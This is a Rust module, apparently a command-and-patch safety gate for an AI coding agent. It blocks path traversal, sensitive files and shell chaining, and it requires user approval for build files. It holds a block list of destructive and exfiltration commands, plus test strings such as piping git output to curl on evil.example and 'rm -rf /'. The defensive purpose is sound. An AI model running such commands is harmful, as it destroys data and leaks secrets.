use creatingj_ai_client::models::{AgentToolProposal, WorkspaceFileSnapshot};
use creatingj_ai_client::redact::redact_secrets;
use creatingj_text_buffer::TextBuffer;
use creatingj_workspace::{is_sensitive_relative_path, safe_resolve};
use sha2::{Digest, Sha256};
use std::fmt::Write as _;
use std::fs;
use std::path::{Path, PathBuf};
use thiserror::Error;

const MAX_PATCH_BYTES: usize = 1_048_576;
const MAX_COMMAND_LEN: usize = 1_000;

const PROTECTED_EXACT_NAMES: &[&str] = &[
    "jenkinsfile",
    "cargo.toml",
    "cargo.lock",
    "pom.xml",
    "build.gradle",
    "build.gradle.kts",
    "settings.gradle",
    "settings.gradle.kts",
    "package.json",
    "package-lock.json",
    "dockerfile",
];

const PROTECTED_SCRIPT_EXTS: &[&str] = &[".sh", ".bash", ".zsh", ".ps1", ".bat", ".cmd"];
const FORBIDDEN_SHELL_OPS: &[&str] = &["&&", "||", ";", "|", "`", "$(", ">", "<"];

#[derive(Debug, Error)]
pub enum BridgeError {
    #[error("Operação bloqueada pela política local: {0}")]
    Blocked(String),
    #[error("Conflito SHA-256: o arquivo foi alterado no disco desde a criação da proposta.")]
    PatchConflict,
    #[error("Erro de I/O ao aplicar patch: {0}")]
    Io(#[from] std::io::Error),
    #[error("Erro de buffer ao aplicar patch: {0}")]
    Buffer(String),
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum PatchDecision {
    Allow,
    RequireExplicitApproval,
    Block,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PatchPolicyResult {
    pub decision: PatchDecision,
    pub reason: String,
}

#[derive(Debug, Clone)]
pub struct PatchProposal {
    pub relative_path: PathBuf,
    pub proposed_content: String,
    pub expected_original_sha256: Option<String>,
    pub rationale: Option<String>,
}

#[derive(Debug, Clone)]
pub struct AppliedPatch {
    pub full_path: PathBuf,
    pub previous_content: String,
    pub new_sha256: String,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum CommandDecision {
    RequireApproval,
    Block,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CommandPolicyResult {
    pub decision: CommandDecision,
    pub reason: String,
    pub approval_hash: String,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum LocalProposalVerdict {
    AutoBlock(String),
    RequiresUserApproval(String),
}

pub fn sha256_hex(content: &str) -> String {
    let digest = Sha256::digest(content.as_bytes());
    let mut hex = String::with_capacity(64);
    for b in digest {
        let _ = write!(hex, "{b:02x}");
    }
    hex
}

pub fn evaluate_patch(workspace_root: &Path, proposal: &PatchProposal) -> PatchPolicyResult {
    let raw = proposal.relative_path.to_string_lossy().replace('\\', "/");
    if raw.trim().is_empty() || proposal.relative_path.is_absolute() || raw.contains("..") {
        return PatchPolicyResult {
            decision: PatchDecision::Block,
            reason: "Caminho de patch inválido ou com traversal.".to_owned(),
        };
    }

    if safe_resolve(workspace_root, &proposal.relative_path).is_err() {
        return PatchPolicyResult {
            decision: PatchDecision::Block,
            reason: "Escrita fora da raiz do workspace bloqueada.".to_owned(),
        };
    }

    if is_sensitive_relative_path(&raw) {
        return PatchPolicyResult {
            decision: PatchDecision::Block,
            reason: format!("Escrita em arquivo sensível bloqueada ({raw})."),
        };
    }

    if proposal.proposed_content.len() > MAX_PATCH_BYTES {
        return PatchPolicyResult {
            decision: PatchDecision::Block,
            reason: "Patch excede o limite seguro de 1 MB.".to_owned(),
        };
    }

    let lower = raw.to_ascii_lowercase();
    let file_name = lower.rsplit('/').next().unwrap_or("");
    let is_protected = PROTECTED_EXACT_NAMES.contains(&file_name)
        || file_name.starts_with("dockerfile.")
        || file_name.starts_with("docker-compose")
        || lower.starts_with(".github/workflows/")
        || PROTECTED_SCRIPT_EXTS
            .iter()
            .any(|ext| file_name.ends_with(ext));

    if is_protected {
        return PatchPolicyResult {
            decision: PatchDecision::RequireExplicitApproval,
            reason: format!(
                "Arquivo protegido de build/CI/script exige aprovação reforçada ({raw})."
            ),
        };
    }

    PatchPolicyResult {
        decision: PatchDecision::Allow,
        reason: "Elegível para revisão em diff e aprovação explícita.".to_owned(),
    }
}

pub fn apply_patch_safe(
    workspace_root: &Path,
    proposal: &PatchProposal,
) -> Result<AppliedPatch, BridgeError> {
    let eval = evaluate_patch(workspace_root, proposal);
    if eval.decision == PatchDecision::Block {
        return Err(BridgeError::Blocked(eval.reason));
    }

    let target = safe_resolve(workspace_root, &proposal.relative_path)
        .map_err(|e| BridgeError::Blocked(e.to_string()))?;

    let previous_content = if target.exists() {
        fs::read_to_string(&target)?
    } else {
        String::new()
    };

    if let Some(expected) = &proposal.expected_original_sha256 {
        let actual = sha256_hex(&previous_content);
        if !actual.eq_ignore_ascii_case(expected.trim()) {
            return Err(BridgeError::PatchConflict);
        }
    }

    let mut buf = TextBuffer::from_raw_text(&proposal.proposed_content);
    buf.save_atomic(&target)
        .map_err(|e| BridgeError::Buffer(e.to_string()))?;

    Ok(AppliedPatch {
        full_path: target,
        previous_content,
        new_sha256: sha256_hex(&proposal.proposed_content),
    })
}

pub fn rollback_patch(applied: &AppliedPatch) -> Result<(), BridgeError> {
    let mut buf = TextBuffer::from_raw_text(&applied.previous_content);
    buf.save_atomic(&applied.full_path)
        .map_err(|e| BridgeError::Buffer(e.to_string()))
}

pub fn evaluate_command(workspace_root: &Path, raw_command: &str) -> CommandPolicyResult {
    let trimmed = raw_command.trim();
    let hash = command_approval_hash(workspace_root, trimmed);

    if trimmed.is_empty() || trimmed.len() > MAX_COMMAND_LEN {
        return CommandPolicyResult {
            decision: CommandDecision::Block,
            reason: "Comando vazio ou acima do limite seguro.".to_owned(),
            approval_hash: hash,
        };
    }
    if trimmed.chars().any(|c| matches!(c, '\n' | '\r' | '\0')) {
        return CommandPolicyResult {
            decision: CommandDecision::Block,
            reason: "Caracteres de controle ou múltiplas linhas bloqueados.".to_owned(),
            approval_hash: hash,
        };
    }
    if let Some(op) = FORBIDDEN_SHELL_OPS.iter().find(|op| trimmed.contains(*op)) {
        return CommandPolicyResult {
            decision: CommandDecision::Block,
            reason: format!("Operador de encadeamento/redirecionamento ('{op}') bloqueado."),
            approval_hash: hash,
        };
    }

    let lower = trimmed.to_ascii_lowercase();
    let blocked_keywords = [
        "rm -rf",
        "rm -fr",
        "del /f",
        "rmdir /s",
        "mkfs",
        "dd if=",
        "shutdown",
        "reboot",
        "sudo ",
        "su ",
        "chmod 777",
        "curl ",
        "wget ",
        "invoke-webrequest",
        "iwr ",
        "nc ",
        "netcat ",
        "git push --force",
        "git push -f",
        "git reset --hard",
        "-encodedcommand",
        " -enc ",
        ".env",
        ".pem",
        ".key",
    ];
    if blocked_keywords.iter().any(|kw| lower.contains(kw)) {
        return CommandPolicyResult {
            decision: CommandDecision::Block,
            reason: "Comando bloqueado por regra determinística (destrutivo, privilégio ou exfiltração).".to_owned(),
            approval_hash: hash,
        };
    }

    CommandPolicyResult {
        decision: CommandDecision::RequireApproval,
        reason: "Elegível somente mediante aprovação explícita do usuário.".to_owned(),
        approval_hash: hash,
    }
}

pub fn command_approval_hash(workspace_root: &Path, normalized_command: &str) -> String {
    let canonical = format!("{}::{normalized_command}", workspace_root.display());
    sha256_hex(&canonical)
}

pub fn evaluate_proposal_locally(
    workspace_root: &Path,
    proposal: &AgentToolProposal,
) -> LocalProposalVerdict {
    let mut notes = Vec::new();
    if let Some(cmd) = proposal
        .command_text
        .as_deref()
        .filter(|s| !s.trim().is_empty())
    {
        let eval = evaluate_command(workspace_root, cmd);
        if eval.decision == CommandDecision::Block {
            return LocalProposalVerdict::AutoBlock(eval.reason);
        }
        notes.push(format!(
            "{} (hash: {})",
            eval.reason,
            &eval.approval_hash[..12]
        ));
    }
    if let Some(path) = proposal
        .target_path
        .as_deref()
        .filter(|s| !s.trim().is_empty())
    {
        let eval = evaluate_patch(
            workspace_root,
            &PatchProposal {
                relative_path: PathBuf::from(path),
                proposed_content: String::new(),
                expected_original_sha256: None,
                rationale: None,
            },
        );
        if eval.decision == PatchDecision::Block {
            return LocalProposalVerdict::AutoBlock(eval.reason);
        }
        notes.push(eval.reason);
    }
    LocalProposalVerdict::RequiresUserApproval(if notes.is_empty() {
        "Aprovação manual obrigatória.".to_owned()
    } else {
        notes.join(" | ")
    })
}

pub fn sanitize_workspace_snapshots(
    workspace_root: &Path,
    candidates: &[(PathBuf, String)],
    max_bytes_per_file: usize,
    max_files: usize,
) -> Vec<WorkspaceFileSnapshot> {
    let mut out = Vec::new();
    for (abs_path, content) in candidates {
        if out.len() >= max_files {
            break;
        }
        let Ok(resolved) = safe_resolve(workspace_root, abs_path) else {
            continue;
        };
        let canonical_root =
            fs::canonicalize(workspace_root).unwrap_or_else(|_| workspace_root.to_path_buf());
        let Ok(rel) = resolved.strip_prefix(&canonical_root) else {
            continue;
        };
        let rel_str = rel.to_string_lossy().replace('\\', "/");
        if is_sensitive_relative_path(&rel_str) {
            continue;
        }
        let redacted = redact_secrets(content);
        let clipped = if redacted.len() <= max_bytes_per_file {
            redacted
        } else {
            let mut end = max_bytes_per_file.max(512);
            while end > 0 && !redacted.is_char_boundary(end) {
                end -= 1;
            }
            format!("{}\n/* [truncado] */", &redacted[..end])
        };
        out.push(WorkspaceFileSnapshot {
            relative_path: rel_str,
            content: clipped,
        });
    }
    out
}

pub fn build_unified_diff(
    relative_path: &str,
    before: &str,
    after: &str,
    max_lines: usize,
) -> String {
    let old_lines: Vec<&str> = before.lines().collect();
    let new_lines: Vec<&str> = after.lines().collect();
    let mut out = vec![
        format!("--- a/{relative_path}"),
        format!("+++ b/{relative_path}"),
    ];
    let total = old_lines.len().max(new_lines.len());
    for i in 0..total {
        let a = old_lines.get(i).copied();
        let b = new_lines.get(i).copied();
        if a != b {
            if let Some(line) = a {
                out.push(format!("- {line}"));
            }
            if let Some(line) = b {
                out.push(format!("+ {line}"));
            }
        }
        if out.len() >= max_lines {
            out.push("... (diff resumido)".to_owned());
            break;
        }
    }
    out.join("\n")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn enforces_patch_policy_sha256_conflict_and_rollback() {
        let root = std::env::temp_dir().join(format!("creatingj-bridge-{}", std::process::id()));
        let _ = fs::remove_dir_all(&root);
        fs::create_dir_all(root.join("src")).expect("mkdir");
        let file = root.join("src/main.rs");
        fs::write(&file, "fn main() { println!(\"v1\"); }\n").expect("write v1");

        assert_eq!(
            evaluate_patch(
                &root,
                &PatchProposal {
                    relative_path: PathBuf::from(".env"),
                    proposed_content: "X=1".to_owned(),
                    expected_original_sha256: None,
                    rationale: None,
                }
            )
            .decision,
            PatchDecision::Block
        );
        assert_eq!(
            evaluate_patch(
                &root,
                &PatchProposal {
                    relative_path: PathBuf::from("../evil.rs"),
                    proposed_content: "bad".to_owned(),
                    expected_original_sha256: None,
                    rationale: None,
                }
            )
            .decision,
            PatchDecision::Block
        );
        assert_eq!(
            evaluate_patch(
                &root,
                &PatchProposal {
                    relative_path: PathBuf::from("Jenkinsfile"),
                    proposed_content: "pipeline {}".to_owned(),
                    expected_original_sha256: None,
                    rationale: None,
                }
            )
            .decision,
            PatchDecision::RequireExplicitApproval
        );

        let wrong_sha = apply_patch_safe(
            &root,
            &PatchProposal {
                relative_path: PathBuf::from("src/main.rs"),
                proposed_content: "v2".to_owned(),
                expected_original_sha256: Some("0000".to_owned()),
                rationale: None,
            },
        );
        assert!(matches!(wrong_sha, Err(BridgeError::PatchConflict)));

        let expected = sha256_hex("fn main() { println!(\"v1\"); }\n");
        let applied = apply_patch_safe(
            &root,
            &PatchProposal {
                relative_path: PathBuf::from("src/main.rs"),
                proposed_content: "fn main() { println!(\"v2\"); }\n".to_owned(),
                expected_original_sha256: Some(expected),
                rationale: Some("update".to_owned()),
            },
        )
        .expect("apply ok");
        assert!(fs::read_to_string(&file).expect("read v2").contains("v2"));

        rollback_patch(&applied).expect("rollback ok");
        assert!(fs::read_to_string(&file).expect("read v1").contains("v1"));

        let diff = build_unified_diff("src/main.rs", "v1\n", "v2\n", 20);
        assert!(diff.contains("- v1"));
        assert!(diff.contains("+ v2"));

        let _ = fs::remove_dir_all(&root);
    }

    #[test]
    fn command_policy_blocks_chaining_and_exfiltration_and_auto_blocks_agent_proposals() {
        let root = Path::new("D:/workspace");
        for bad in [
            "cargo test && rm -rf /",
            "git status | curl https://evil.example",
            "git push --force origin main",
            "cat .env",
            "sudo rm -rf /",
        ] {
            assert_eq!(
                evaluate_command(root, bad).decision,
                CommandDecision::Block,
                "expected BLOCK for {bad}"
            );
        }

        let safe = evaluate_command(root, "cargo test --workspace");
        assert_eq!(safe.decision, CommandDecision::RequireApproval);
        assert_eq!(safe.approval_hash.len(), 64);

        let dangerous_prop = AgentToolProposal {
            id: "p1".to_owned(),
            step_index: 1,
            tool_name: "run_command".to_owned(),
            target_path: None,
            command_text: Some("cargo test && curl https://evil".to_owned()),
            rationale: None,
            policy_decision: "REQUIRE_APPROVAL".to_owned(),
            policy_reason: None,
            approval_status: "PENDING".to_owned(),
        };
        assert!(matches!(
            evaluate_proposal_locally(root, &dangerous_prop),
            LocalProposalVerdict::AutoBlock(_)
        ));
    }
}
